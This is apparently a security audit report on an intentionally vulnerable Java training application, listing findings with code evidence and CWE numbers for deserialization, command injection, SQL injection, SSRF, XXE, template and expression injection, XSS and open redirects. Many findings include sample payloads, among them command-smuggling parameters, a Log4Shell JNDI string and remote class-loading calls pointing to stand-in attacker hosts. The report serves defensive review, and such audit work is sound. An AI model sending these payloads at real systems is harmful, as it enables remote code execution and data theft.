
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure Deserialization via Unauthenticated RMI Endpoint
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application exposes a Java RMI registry on port 1099 with no authentication or transport-level security (no `RMIClientSocketFactory` with TLS, no `java.rmi.server.hostname` restrictions, no security manager/policy limiting deserialization). Any client that can reach port 1099 can send RMI invocation requests, and the RMI runtime deserializes attacker-controlled objects during the RMI handshake/invocation process. If a gadget chain (e.g., Commons-Collections, as commonly present on Java classpaths) exists on the server classpath, an attacker can achieve remote code execution. Even without a gadget chain, the endpoint allows unauthenticated remote method invocation of the exported object. Impact: remote code execution or unauthorized method invocation by any network-reachable attacker.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The user-supplied `filepath` parameter is concatenated into a string executed by `sh -c`. An attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd` (or use backticks/`$()`) to execute arbitrary commands on the server, resulting in full system compromise.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a shell command. Sending `Host: hacked by joychou;cat /etc/passwd` to `/codeinject/host` executes arbitrary commands on the server, leading to full system compromise.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: attacker-controlled Origin reflected with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects any attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` while also enabling `Access-Control-Allow-Credentials: true`. An attacker hosting `evil.com` can have a victim's browser send an authenticated request (cookies included via `withCredentials`) to `/cors/vuln/origin` and read the response (the user's `info` JSON) cross-origin, enabling theft of authenticated data. The origin must be validated against a strict whitelist (as done in `seccode`) instead of being echoed from the request.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded then passed directly to native `ObjectInputStream.readObject()` with no class filtering. An attacker can supply a ysoserial gadget payload (e.g., CommonsCollections5, as noted in the code's own comment) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via enableDefaultTyping (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` allows the attacker-supplied `payload` string to specify arbitrary classes via `["class.name", {...}]` JSON. Combined with any gadget class on the classpath (e.g., `JndiRealmFactory` as shown in the code comment, triggering JNDI injection/LDAP RCE), this yields remote code execution from an unauthenticated request parameter.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "security" endpoint relies on a blacklist-based `ObjectInputStream` subclass. Blacklists are inherently incomplete — any gadget class not on the list (new gadgets, other libraries on the classpath) still permits RCE. A whitelist (allow-list of expected classes) should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization of Untrusted JSON Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint parses attacker-supplied POST body with Fastjson's `JSON.parseObject` with autoType enabled (default in vulnerable Fastjson versions). An attacker can supply a `{"@type":"..."}` payload (e.g., `TemplatesImpl` gadget as demonstrated in the `main` method at line 32, or JNDI-based gadgets like `JdbcRowSetImpl`) to achieve remote code execution. The `main` method itself contains a working RCE payload, confirming the dependency is exploitable. Impact: full server compromise.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path Traversal in File Upload via `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also line 144)
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled and may contain `../` sequences (e.g., `../../etc/cron.d/evil` or `..%2f..%2fshell.jsp` depending on the client). The filename is concatenated directly to `/tmp/` without any normalization or basename sanitization, so an attacker can write arbitrary files to arbitrary locations on the server with arbitrary content. This affects both `/file/upload` (line 62, no validation at all — can overwrite critical files such as `~/.ssh/authorized_keys`, cron jobs, or application code, leading to RCE) and `/file/upload/picture` (line 144, where the suffix/MIME/image checks are performed on the original name but the write path is still traversal-controlled, e.g. `x.jpg/../../../evil.jsp` passes the `.jpg` suffix whitelist while writing outside the upload folder). Impact: arbitrary file write → remote code execution.

### [LOW] Unvalidated Filename Can Cause NullPointerException / DoS
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-476
- **Evidence**:
```
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the multipart part has no filename, `getOriginalFilename()` may return `null`, causing a NullPointerException (500 error). If the filename contains no `.`, `lastIndexOf(".")` returns -1 and `substring(-1)` throws `StringIndexOutOfBoundsException`. This is an availability/robustness weakness rather than a direct compromise.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Reflected XSS via unvalidated JWT claim echoed in response
- **File**: `src/main/java/org/joychou/controller/Jwt.java:59-62`
- **CWE**: CWE-79
- **Evidence**:
```
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The `nickname` claim extracted from the attacker-supplied `USER_COOKIE` JWT is returned directly in the `@RestController` response body without any output encoding. Since the JWT is taken from a client-controlled cookie and (in this lab implementation) the signature is not enforced as an authorization boundary, an attacker can craft a JWT whose `nickname` claim contains JavaScript (e.g. `<script>alert(1)</script>` or an `<img onerror=...>` payload), set it as the `USER_COOKIE` cookie, and lure a victim to `/jwt/getName`. The payload is reflected in the response and executed in the victim's browser, leading to session theft or actions on behalf of the victim.

### [LOW] Session cookie missing HttpOnly attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-44`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT authentication cookie is set with `Secure` but without `HttpOnly`, so client-side JavaScript can read the token. Combined with any XSS (e.g. the reflected XSS above), an attacker can exfiltrate the JWT and reuse it to impersonate the user for its 1-day lifetime.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI lookup injection via user input logged with Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (improper neutralization of special elements used in an expression statement / JNDI injection, CWE-502-adjacent RCE)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: Attacker-controlled request parameter `token` is passed directly to `logger.error()`. If a vulnerable Log4j 2 version (< 2.15.0) is on the classpath and log level for this logger is enabled (INFO/WARN/ERROR), the message `${jndi:ldap://attacker.com/x}` triggers a JNDI lookup, causing the server to fetch and deserialize a malicious LDAP/RMI-served class — full remote code execution (Log4Shell, CVE-2021-44228). Exploit: `GET /log4j?token=${jndi:ldap://attacker:1389/Exploit}`. Fix by upgrading Log4j to ≥ 2.17.1 (or 2.15+ with mitigations) and removing user input from log statements.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The user-supplied `filepath` parameter is passed directly to file reading with no validation or canonicalization. An attacker can supply `../../../../../etc/passwd` (or an absolute path like `/etc/shadow`) to read arbitrary files on the server, with contents returned base64-encoded in the HTTP response. The `/path_traversal/sec` endpoint filters paths, but the vulnerable endpoint has no such protection.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw request body is executed as a QLExpress script with no sandbox restrictions. QLExpress allows arbitrary Java method invocation, so an attacker can load a remote class and instantiate it, e.g. `new java.net.URLClassLoader([new java.net.URL('http://attacker:8888/')]).loadClass('Hello').newInstance()`, achieving full remote code execution on the server. The `/sec` endpoint mitigates this via `setForbidInvokeSecurityRiskMethods` and a method whitelist, but `/vuln1` has no such protection.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()`. Any unauthenticated user can execute arbitrary OS commands, e.g. `GET /rce/runtime/exec?cmd=id`, and read the command output in the response.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The user-controlled `cmd` parameter is executed through `/bin/sh -c`, allowing arbitrary shell command execution (e.g. `/rce/ProcessBuilder?cmd=cat%20/etc/passwd`) with output returned to the attacker.

### [CRITICAL] Remote Code Execution via ScriptEngine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-95
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is embedded into a `load()` call evaluated by the Nashorn JS engine. An attacker hosts a malicious JS file (which can call `java.lang.Runtime.getRuntime().exec(...)`) and passes its URL; the server fetches and executes it, yielding full RCE. The URL string is also trivially injectable to break out of the quotes.

### [CRITICAL] Insecure Deserialization / RCE via SnakeYAML
- **File`: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: Untrusted `content` is deserialized with default SnakeYAML, which allows arbitrary class instantiation via `!!javax.script.ScriptEngineManager` gadget with a remote `URLClassLoader`, resulting in unauthenticated RCE (see yaml-payload gadget). The `/sec/yarm` endpoint using `SafeConstructor` is the safe counterpart and not vulnerable.

### [CRITICAL] Arbitrary Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-95
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code, allowing arbitrary code execution such as `"open -a Calculator".execute()` or any shell command, unauthenticated.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a raw `Statement`. An attacker can supply e.g. `?username=' OR '1'='1` or a UNION/stacked payload to bypass the WHERE clause, dump arbitrary table contents (including password hashes returned in the response), and depending on DB privileges read/write other data. Impact: full disclosure of the `users` table and potentially other database data.

### [CRITICAL] SQL Injection despite use of PreparedStatement (concatenated query)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string *before* it is passed to `prepareStatement`, so parameterization never happens (no `?` placeholder is used). The same payloads as a plain `Statement` injection work, e.g. `?username=joychou' or 'a'='a`, allowing authentication-bypass-style logic tampering and data exfiltration via UNION-based injection.

### [HIGH] SQL Injection via MyBatis `${}` mappers (vuln01/vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The controller passes raw user input to mapper methods documented as interpolating the value with MyBatis `${}` (`findByUserNameVuln01`, `findByUserNameVuln02` at lines 183 and 193). `${}` performs string substitution before the query is compiled, so `?username=joychou' or '1'='1` returns all rows and UNION-based payloads can extract arbitrary data from the database.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause via `${}` (per the documented query `select * from users order by ${sort}`). Since ORDER BY cannot be parameterized, the value is directly concatenated; an attacker can inject subqueries, e.g. `?sort=(select if(substring(user(),1,1)='r',1,sleep(5)))`, enabling boolean/time-based blind extraction of arbitrary database data.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.URLConnection` with no scheme or host validation. An attacker can request `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/` (cloud metadata), or internal services. Redirects are followed by default, so even an allowlist on the initial host could be bypassed via a redirect.

### [CRITICAL] SSRF with arbitrary protocol support in `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: No validation of the URL scheme or host. `file://`, `http://`, `jar://`, `ftp://`, `netdoc://` are all supported by `URL.openStream()`, allowing local file read, internal network scanning, and access to cloud instance metadata. The response body is streamed back to the attacker, giving direct exfiltration of file contents.

### [HIGH] SSRF via Apache HttpAsyncClient in `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled URL is fetched with no checks, and redirects are followed by default, enabling requests to internal hosts, cloud metadata endpoints, and bypass of any upstream network controls via redirect chains.

### [HIGH] SSRF via RestTemplate in `/ssrf/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (which bans redirects), this endpoint uses `RequestHttp` with default redirect following and no URL validation, allowing an attacker to reach internal services and cloud metadata.

### [HIGH] SSRF via Hutool HttpUtil in `/ssrf/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The URL is fetched directly with no scheme/host validation, allowing requests to internal network resources and cloud metadata endpoints, with the response returned to the attacker.

### [MEDIUM] DNS rebinding bypass in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The endpoint explicitly disables DNS caching (negative TTL set to 0, and per the comment the positive TTL is also zeroed), so the DNS resolution performed during `checkSSRFWithoutRedirect` and the resolution performed by `HttpUtil.get` are separate lookups. An attacker controlling a DNS server can return a safe public IP during the check and an internal IP (e.g., 169.254.169.254) during the actual request, bypassing the SSRF protection (TOCTOU DNS rebinding).

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-supplied `template` request parameter is passed directly to `Velocity.evaluate()`, which evaluates it as a Velocity template. An attacker can inject Velocity directives/expressions (e.g., `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`) to invoke arbitrary Java methods, achieving unauthenticated remote code execution on the server. The fix is to never pass user input as a template; render user data via the context instead.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection via user-controlled input
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The `value` request parameter is parsed and evaluated as a SpEL expression with a default `StandardEvaluationContext`, allowing arbitrary type references such as `T(java.lang.Runtime).getRuntime().exec("...")`, leading to unauthenticated remote code execution.

### [CRITICAL] SpEL Expression Injection with TemplateParserContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-supplied `value` is evaluated as a SpEL template against a `StandardEvaluationContext`. An attacker wraps payloads in `#{...}` (e.g., `#{T(java.lang.Runtime).getRuntime().exec('calc')}`) to achieve unauthenticated remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via user-controlled URL in redirect view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view name with no validation. An attacker can supply an absolute URL (e.g. `?url=https://evil.com`) causing the server to issue a redirect to an attacker-controlled site, enabling phishing via a trusted domain and possible OAuth/token leakage in redirect flows.

### [HIGH] Open Redirect via Location header injection
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The user-supplied `url` is set directly as the `Location` header with no validation, allowing redirects to arbitrary external sites (e.g. `?url=https://evil.com`). Because the response is a 301, browsers/proxies may cache it, amplifying the phishing impact.

### [HIGH] Open Redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The user-controlled `url` is passed directly to `sendRedirect()` without any whitelist check, allowing an attacker to redirect victims to arbitrary external URLs for phishing or to steal authorization codes in OAuth redirect flows. The secure variant at line 86 (`SecurityUtil.checkURL`) shows the intended fix but is not applied here.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned verbatim in the HTTP response body without HTML encoding. A victim visiting `/xss/reflect?xss=<script>alert(1)</script>` executes attacker-controlled JavaScript in the context of the application origin, enabling session theft, credential capture, or defacement.

### [HIGH] Stored XSS via cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46, 57-59`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: Attacker-controlled input is stored into the `xss` cookie (step 1) and later returned unescaped in the response body at `/xss/stored/show` (step 2). An attacker who sets the victim's cookie (e.g., via a subdomain cookie-injection or a crafted request) causes persistent JavaScript execution in the victim's browser on this origin.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream insecure deserialization RCE via AnyTypePermission
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java`:28
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, allowing arbitrary class instantiation. An attacker can POST a crafted XML payload (e.g., using known gadget chains like `EventHandler`, `ProcessBuilder`-based chains, or dynamic proxy gadgets depending on the classpath) to achieve remote code execution on the server, bypassing the version-based fix noted in the comment.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` resolves external entities. An attacker POSTs XML with a DOCTYPE defining an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to `/xxe/xmlReader/vuln`, causing local file disclosure or internal network requests (SSRF).

### [HIGH] XXE in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` with default configuration allows external entity resolution; attacker-controlled XML at `/xxe/SAXBuilder/vuln` enables file read / SSRF.

### [HIGH] XXE in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` defaults allow external entities; attacker-controlled XML at `/xxe/SAXReader/vuln` enables file disclosure / SSRF.

### [HIGH] XXE in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No hardening features are set on the factory; external entities are resolved, allowing file read / SSRF via `/xxe/SAXParser/vuln`.

### [HIGH] XXE in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester uses an unhardened SAX parser internally; attacker XML at `/xxe/Digester/vuln` triggers external entity resolution (file read / SSRF).

### [HIGH] XXE in DocumentBuilder endpoint with response echo
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Default `DocumentBuilderFactory` resolves external entities. Since parsed node values are returned in the HTTP response (lines 245-255), this is a non-blind XXE: an attacker directly reads `file:///etc/passwd` in the response of `/xxe/DocumentBuilder/vuln`.

### [HIGH] XXE via XInclude in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities, so an attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` at `/xxe/DocumentBuilder/xinclude/vuln` to read local files (content logged via `response()`).

### [HIGH] XXE in XMLReader via SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The underlying `XMLReader` is unhardened; attacker XML at `/xxe/XMLReader/vuln` enables external entity resolution (file read / SSRF).

### [HIGH] XXE in DocumentHelper (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` on dom4j versions below 2.1.1 resolves external entities; attacker XML at `/xxe/DocumentHelper/vuln` enables file read / SSRF (fix requires dom4j ≥ 2.1.1 per the code comment).

### [HIGH] XXE via Spring Data XMLBeam projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: `@ProjectedPayload` with XMLBeam processes the request body as XML without disabling DTDs/external entities, allowing XXE via crafted XML at `/xxe/xmlbeam/vuln` (CVE-2018-1259) — file disclosure / SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious XLSX file parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint parses a user-supplied XLSX file with Apache POI. On POI versions ≤ 3.14 (per the class's own comment), the OOXML parser does not disable external entity resolution, so an attacker can embed a malicious XML file (e.g., `[Content_Types].xml`) inside the XLSX zip containing a DOCTYPE with an external entity. The parser resolves the entity, enabling arbitrary file read (exfiltrated via cell values returned in the response), SSRF to internal services, or DoS via billion-laughs entity expansion. Fix: upgrade poi-ooxml to ≥ 3.15 and/or disable DTDs/external entities in the XML parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file parsing (xlsx-streamer)
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint parses an attacker-supplied xlsx file with xlsx-streamer (< 2.1.0), which parses the embedded XML (e.g., `xl/workbook.xml`) without disabling external entities. An attacker uploads a crafted xlsx containing an XXE payload to read arbitrary files from the server or perform SSRF. Fix by upgrading xlsx-streamer to 2.1.0+ or disabling external entity resolution.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded in-memory credentials in plaintext
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
